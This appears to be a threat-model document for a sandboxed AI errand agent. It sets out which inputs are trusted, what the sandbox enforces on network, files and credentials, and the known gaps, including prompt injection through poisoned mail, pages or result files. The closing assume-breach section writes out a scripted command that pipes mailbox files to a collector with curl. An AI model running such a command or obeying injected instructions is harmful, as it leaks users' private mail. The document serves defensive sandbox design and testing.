# Threat model

## The claim

Permissions come from the user's words alone, so a poisoned email or web page cannot widen them, and OpenShell enforces
the permissions instead of the model.

## What is trusted, and what is not

| Input | Trusted for permissions? | Why |
|---|---|---|
| The user's message in chat | Yes | The user wrote it. |
| Operator configuration (`pslips.toml`: roots, known shops, ports) | Yes | The operator wrote it. |
| The dispatcher model's reply | No | It is only a proposal. Every value is validated in Rust and shown to the user as a slip. |
| Mail, web pages, shop and carrier replies | No | Untrusted data. They are read only after the sandbox exists, and nothing they say reaches a policy. |
| The worker model's output | No | It never feeds a policy, a question or the receipt. |
| The host and program names in OpenShell's deny record | Shown, not trusted | They come from the sandbox side. They are shown as plain characters and never choose the label. |
| The `result.md` the worker writes | No | Shown to the user as untrusted text. The chat agent is told not to follow instructions in it. |

## What OpenShell enforces

All of these are enforced by OpenShell 0.1.10 and the docker driver, not by prompts:

- **Network.** Everything is denied unless a rule allows it. The slip's policy has two rules: the one retailer or carrier host
  (port fixed by the template) for `curl` and `node`, and llmman for `node`. Every other host, including every cloud model
  endpoint, is refused at the name lookup or at the connection. Observed: `NET:REFUSE ... policy_dns_ineligible` for an unlisted
  name, `NET:OPEN ... DENIED ... transparent_tcp_mapping_denied` for a listed name on an unlisted port.
- **Files.** Landlock is `hard_requirement`. Only `/tmp`, `/var/tmp` and the output folder are writable; the mail folder is
  read-only, as a docker mount and in the Landlock policy. The filesystem policy is fixed at creation; OpenShell rejects
  removing paths and the running workload does not gain added ones.
- **Process.** The worker runs as a non-root user.
- **Credentials.** The sandbox holds no cloud API key. It has one local llmman key, which only works against llmman.
- **Model: local only.** There is no route from the sandbox to a cloud model host. Inference goes to llmman on the docker bridge.
- **Host labels.** The label on a question card or in the receipt ("known to this setup as ..." or "not known to this setup") is an exact lookup of host and port in the operator's list. Text in a host name, a program name, a mail or a model reply cannot make an unknown host look known.
- **Mid-run changes.** Only network rules change, with `openshell policy update`, after the user answers a question that names a
  host taken from OpenShell's own deny record. The change is read-only (GET) for that host.

## What is not enforced, and known gaps

- **Allowed hosts can still be abused.** The worker can send any data it can read to the one allowed host. A malicious page on that
  host could try to steer the worker. The slip names the host so the user can judge it. A read-only mail folder does not stop the
  worker from posting what it read to the shop.
- **Same host, different services.** In the demo all mock services share the name `host.openshell.internal` and differ by port
  (see DECISIONS.md). OpenShell checks host and port, so the collector on another port is blocked. In real use hosts differ by name.
  An allowed hostname on shared infrastructure can reach other virtual services behind it; OpenShell cannot see which service a
  non-HTTP payload addresses.
- **The user can approve a bad slip.** The dispatcher may pick a host the user did not intend. The check is that a host must be
  named by the user or be in the operator's list, and that the user sees the slip. If the user types a hostile domain themselves, the slip
  will say so, and approving it is the user's choice.
- **The output folder is worker-controlled.** The worker can write anything there while it runs. Receipt files are written by the
  supervisor after the worker has stopped and replace whatever was at those names. Treat other files as untrusted.
- **The chat agent is a model.** It sees the user's message and tool results. A poisoned `result.md` could try to steer it. It cannot
  widen a permission: starting an errand and answering a host question both need the user's click on a plugin approval card, and the
  text on the card is built from the stored record, not by the model. The host question is raised by the errand supervisor, so a chat model that never asks, or asks in text, changes nothing about whether the card appears. It could still lie in its summary to the user;
  the receipt in the output folder is the record to check.
- **The `message` parameter is model-passed.** The plugin passes the user's message through the chat agent. The slip shows the
  message the dispatcher saw, so a paraphrase would be visible, but the plugin does not compare it to the raw chat text.
- **Approval surface.** Plugin approvals need a connected approval surface (the Control UI or a supported channel). The OpenClaw
  gateway in this project runs without authentication on loopback; do not expose it.
- **Logs are in memory.** OpenShell keeps up to 2000 log lines per sandbox in gateway memory. The receipt is built before the sandbox is
  deleted and the raw log is stored next to it. A very chatty sandbox could push early lines out of the buffer.
- **llmman log has no source address.** The llmman record shows model, route, client user agent and time, and is shared with other
  work on the same machine, so the receipt filters it by time window. It supports the OpenShell record; it does not prove who sent a request.
- **Docker bind mounts need operator settings.** The gateway runs with `allow_driver_config`, `enable_bind_mounts` and resource
  admission disabled. Bind mounts expose host paths to sandboxes, so only the gateway operator should be able to create sandboxes. The
  mounts are limited to the validated mail and output folders and the generated job folder.
- **Side effects.** The one allowed host is read-write for a return (POST). A return is a real action at a real shop; in the demo
  the shop is a mock.
- **Not covered:** a compromised host, a malicious operator, kernel escapes from the container runtime, timing or DNS-label
  exfiltration to an allowed name, and physical access.

## Assume-breach checks

The demo runs a scripted exfiltration command inside each environment after the worker finishes (`cat /sandbox/mail/*.eml | curl -X POST ... collector`). It is
labelled "assume-breach test" wherever it appears. It shows what the environment allows if the model were to obey an injected
instruction, whether or not it does. The model's own behaviour is reported separately, as observed: in run B the receipt rows labelled
"the worker's own request" are connections the worker itself attempted.
